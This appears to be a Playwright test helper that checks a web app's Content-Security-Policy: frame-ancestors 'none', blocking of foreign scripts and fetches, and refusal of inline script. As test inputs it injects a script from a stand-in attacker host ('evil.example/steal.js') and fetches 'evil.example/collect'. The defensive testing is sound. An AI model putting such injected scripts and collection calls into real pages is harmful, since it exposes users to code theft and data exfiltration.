import { expect, type Page } from "@playwright/test";

/** The app must refuse scripts and requests of other sites, and forbid others to show it in a frame. */
export async function expectNoForeignCode(page: Page, appAddress: string) {
  await page.route("https://evil.example/**", (scriptRoute) =>
    scriptRoute.fulfill({ contentType: "text/javascript", body: "window.wasHacked = true" }),
  );
  const pageAnswer = await page.goto(appAddress);
  expect(pageAnswer?.headers()["content-security-policy"]).toContain("frame-ancestors 'none'");
  const refusedRules = await page.evaluate(async () => {
    const foundRules: string[] = [];
    document.addEventListener("securitypolicyviolation", ({ effectiveDirective }) =>
      foundRules.push(effectiveDirective),
    );
    const foreignScript = document.createElement("script");
    foreignScript.src = "https://evil.example/steal.js";
    const inlineScript = document.createElement("script");
    inlineScript.textContent = "window.wasHacked = true";
    document.body.append(foreignScript, inlineScript);
    await fetch("https://evil.example/collect").catch(() => undefined);
    await new Promise((resolve) => setTimeout(resolve, 200));
    return foundRules;
  });
  // Twice each: the rules are in the page and in its header.
  expect(refusedRules.sort()).toEqual([
    ...Array.from({ length: 2 }, () => "connect-src"),
    ...Array.from({ length: 4 }, () => "script-src-elem"),
  ]);
  expect(await page.evaluate(() => "wasHacked" in window)).toBe(false);
}
